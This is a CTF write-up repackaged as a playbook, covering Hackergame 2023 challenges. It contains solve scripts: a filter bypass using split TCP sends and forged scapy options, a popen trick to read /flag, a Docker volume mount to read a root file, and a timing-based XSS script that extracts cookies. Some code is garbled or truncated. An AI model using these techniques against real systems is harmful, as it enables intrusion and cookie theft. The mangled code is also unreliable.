# 2023 Hackergame Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-882B9D9022351A04`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/LetianYuan/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/LetianYuan/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

https://cnhktrz3k5nc.hack-challenge.lug.ustc.edu.cn:13202/?similarity=100 <REDACTED_FLAG>

## Concept

https://cnhktrz3k5nc.hack-challenge.lug.ustc.edu.cn:13202/?similarity=100 <REDACTED_FLAG>

## Objective

Reproduce the documented solution for 2023 Hackergame Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 组委会模拟器
- JSON ⊂ YAML?
- Git? Git!
- Docker for Everyone

## Tools

python, pwntools, file, git, docker

## Phases

### analysis: 组委会模拟器

<REDACTED_FLAG>

```python
import requests
import requests.utils
import time
import json
import re
from tqdm import tqdm

BASE_URL = "http://{target_ip}:10021"

def getSession():
    requests.get(f"{BASE_URL}/api/checkToken")
    response = requests.get(
        url=f"{BASE_URL}/api/checkToken?token=",
        headers={
            "Connection": "close",
            "Accept-Encoding": "gzip, deflate",
            "Referer": "http://{target_ip}:10021/api/checkToken",
            "Accept-Language": "zh-CN,zh;q=0.9",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.5195.54 Safari/537.36",
            "Upgrade-Insecure-Requests": "1",
            "Host": "{target_ip}:10021"
        },
        allow_redirects=False
    )
    return requests.utils.dict_from_cookiejar(response.cookies)["session"]

def deleteMessage(idx, my_session):
    response = requests.post(
        f"{BASE_URL}/api/deleteMessage",
        headers={"Cookie": f"session={my_session}",
                 "Accept": "application/json, text/plain, */*",
                 "Content-Type": "application/json",
                 "Referer": "http://{target_ip}:10021/",
                 "Origin": "http://{target_ip}:10021",
                 "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.5195.54 Safari/537.36"},
        json={"id": idx}
    )
    print(response.content.decode("utf-8"))

if __name__ == "__main__":
    my_session = getSession()
    response = requests.post(f"{BASE_URL}/api/getMessages",
                             headers={"Cookie": f"session={my_session}",
                                      "Accept": "application/json, text/plain, */*"})
    start = time.perf_counter()
    messages = json.loads(response.content.decode("utf-8"))['messages']
    pattern = re.compile(r"^.*hack\[.*\].*$")
    idx = 0
    for message in messages:
        while True:
            end = time.perf_counter()
            if message["delay"] < end - start:
                if pattern.match(message['text']):
                    deleteMessage(idx, my_session)
                break
        idx += 1
    response = requests.post(f"{BASE_URL}/api/getflag",
                             headers={"Cookie": f"session={my_session}",
                                      "Accept": "application/json, text/plain, */*"})
    print(response.content.decode("utf-8"))
```

### analysis: JSON ⊂ YAML?

https://stackoverflow.com/questions/21584985/what-valid-json-files-are-not-valid-yaml-1-1-files <REDACTED_FLAG> <REDACTED_FLAG>

**Expected:** {"b":1, "b":123456e9999}

### analysis: Git? Git!

<REDACTED_FLAG>

```bash
git reflog
git reset --hard 505e1a3
```

### analysis: Docker for Everyone

<REDACTED_FLAG>

```bash
docker run -v /flag:/flag -it --rm alpin
cat flag
```

### analysis: 惜字如金 2.0

<REDACTED_FLAG>

```python
cod_dict = [
    'nymeh1niwemflcir}echaet#',
    'a3g7}kidgojernoetllsup?h',
    'ulw!ff5soadrhwnrsnstnoeq',
    'ct{{l-findiehaai{oveatas',
    'ty9kxborszstgguyd?!blm-p'
]
```

### analysis: 流式星球

<REDACTED_FLAG>

```python
import cv2
import numpy as np

def generate_video(buffer, output_file, frame_width, frame_height):
    frame_count = len(buffer) // (frame_width * frame_height * 3)
    buffer = buffer.reshape((frame_count, frame_height, frame_width, 3))
    print(buffer.shape)
    fourcc = cv2.VideoWriter_fourcc(*"mp4v")
    video_writer = cv2.VideoWriter(output_file, fourcc, 30.0, (frame_width, frame_height))
    for i in range(frame_count):
        frame = buffer[i]
        video_writer.write(frame)
    video_writer.release()

def approximate(width, height):
    for i in range(101):
        tmp = 135146688 + i
        if tmp % (3 * width * height) == 0:
            return tmp

if __name__ == "__main__":
    np.set_printoptions(threshold=np.inf)
    buffer = np.fromfile("video.bin", dtype=np.uint8)
    print(buffer.shape)
    width = 61 * 7
    height = 759
    buffer = np.pad(buffer, (0, approximate(width, height) - len(buffer)), 'constant')
    print(buffer.shape)
    generate_video(buffer, "output.mp4", width, height)
```

### flag_recovery: Komm, süsser Flagge

第一小问和第二小问都可以用以下脚本 第三小问如下，flag3直接用wireshark抓包即可（你如果想要做出来第三小问，肯定是需要用wireshark抓包的），其实主要因为我不知道这个scapy库如何获取res2中的HTTP响应内容 <REDACTED_FLAG> <REDACTED_FLAG> <REDACTED_FLAG>

```python
import socket

client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client.connect(("{target_ip}", 18080))
client.send(b"PO")
client.send(b"ST / HTTP/1.1\r\nHost: {target_ip}:18080\r\n")
client.send(b"Content-Type: text/plain;charset=utf-8\r\n")
client.send(b"Content-Length: 100\r\n")
client.send(b"\r\n")
client.send(b"")
msg = client.recv(1024)
print(msg.decode("utf-8"))
```

### flag_recovery: Komm, süsser Flagge (command 2)

第一小问和第二小问都可以用以下脚本 第三小问如下，flag3直接用wireshark抓包即可（你如果想要做出来第三小问，肯定是需要用wireshark抓包的），其实主要因为我不知道这个scapy库如何获取res2中的HTTP响应内容 <REDACTED_FLAG> <REDACTED_FLAG> <REDACTED_FLAG>

```python
import scapy.all as scapy
import random

dst_ip = "{target_ip}"
dst_port = 18082
src_port = random.randint(8000, 60000)
bypass = "GET / HTTP"
data = (
    "POST / HTTP/1.1\r\n"
    "Host: {target_ip}:18082\r\n"
    "Content-Type: text/plain;charset=utf-8\r\n"
    "Content-Length: 100\r\n"
    "\r\n"
    ""
)
spk1 = scapy.IP(dst=dst_ip) / scapy.TCP(dport=dst_port, sport=src_port, flags="S",
                                        options=[("SAck", bypass), ("EOL", None)])
res1 = scapy.sr1(spk1)
ack1 = res1[scapy.TCP].ack
ack2 = res1[scapy.TCP].seq + 1
spk2 = scapy.IP(dst=dst_ip) / scapy.TCP(dport=dst_port, sport=src_port, seq=ack1, ack=ack2, flags="A",
                                        options=[("SAck", bypass), ("EOL", None)])
scapy.send(spk2)

da1 = scapy.IP(dst=dst_ip) / scapy.TCP(dport=dst_port, sport=src_port, seq=ack1, ack=ack2, flags=24,
                                       options=[("SAck", bypass), ("EOL", None)]) / data
res2 = scapy.sr1(da1)
```

### flag_recovery: 为什么要打开 /flag 😡（非预期解）

（未完成第二问） <REDACTED_FLAG>

```c
#include 
#include 
#include 
#include 

int main(int argc, const char *argv[]) {
    FILE* f = popen(". /flag", "r");
    char buff[1024];
    fgets(buff, 1024, f);
    printf("%s", buff);
    fclose(f);
}
```

### analysis: 微积分计算小练习 2.0（未完成）

输入"+document["cookie"]+"可以XSS 以下是时间攻击获得cookie的方法 以下是post请求获得cookie的办法 但是以上两个脚本都有一个问题，document.cookie是无法跨越获得cookie的

```python
from pwn import *
import string
from tqdm import tqdm

def crack(content):
    # context(os="linux", arch="amd64", log_level="debug")
    context(os="linux", arch="amd64", log_level="critical")
    p = remote("{target_ip}", 10053)
    p.recvuntil(b'Please input your token: ')
    p.sendline(b'')
    p.recv(1000)
    p.recv(1000)
    document = (f""
                f"if(document.cookie.startsWith('{content}'))"
                f"while (true);\nEOF").encode()

    p.sendline(document)
    result = p.recvall().decode("utf-8")
    return "Killed" in result

if __name__ == "__main__":
    content = ""
    try:
        while True:
            flag = True
            for e in tqdm(
                    " %ABCDEF0123456789abcdefghijklmnopqrstuvwxyzGHIJKLMNOPQRSTUVWXYZ!\"#$&'()*+,-./:;?@[\\]^_`{|}~"
            ):
                if flag:
                    while True:
                        try:
                            if crack(content + e):
                                content = content + e
                                print(content)
                                flag = False
                            break
                        except:
                            pass
    except KeyboardInterrupt:
        print(content)
```

### analysis: 微积分计算小练习 2.0（未完成） (command 2)

输入"+document["cookie"]+"可以XSS 以下是时间攻击获得cookie的方法 以下是post请求获得cookie的办法 但是以上两个脚本都有一个问题，document.cookie是无法跨越获得cookie的

Documented artifact:

    
    
    Document

    
    
        
    
    
        window.onload = function () {
            document.getElementById("autosubmit").submit();
        }
    

EOF

document.getElementById("autosubmit").submit(); -->

### analysis: 小 Z 的谜题

本质上是往5 * 5 * 5的立方体里塞长方体，score是长方体的不同坐标的顶点的数量 以下脚本是还没有想明白这一点的时候写的 020203020235022403022435034545044504230235232415240203242401341434342413350135351545450103451504 020203020235022403022435034545044504230435232413240203242401341434342413350135351545450103451504 012402020335023534023545030202034501040423044513132402240235242535341412350102351501450125451515 <REDACTED_FLAG> <REDACTED_FLAG> <REDACTED_FLAG>

**Expected:** #include 
#include 
#include 
#include 

using namespace std;

struct Single {
    int a;
    int b;

    Single(int a, int b) : a(a), b(b) {}

    bool conflict(Single &o) const {
        return !(b  v;
constexpr int CONSTRNT_CNT = 16;
//int constraints[6][3] = {
//        {2, 2, 3},
//        {2, 2, 2},
//        {1, 4, 4},
//        {1, 2, 4},
//        {1, 2, 2},
//        {1, 1, 3},
//};
//int constraints_count[6] = {3, 5, 7, 9, 13, 16};
int constraints[CONSTRNT_CNT]

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/LetianYuan/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/LetianYuan/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
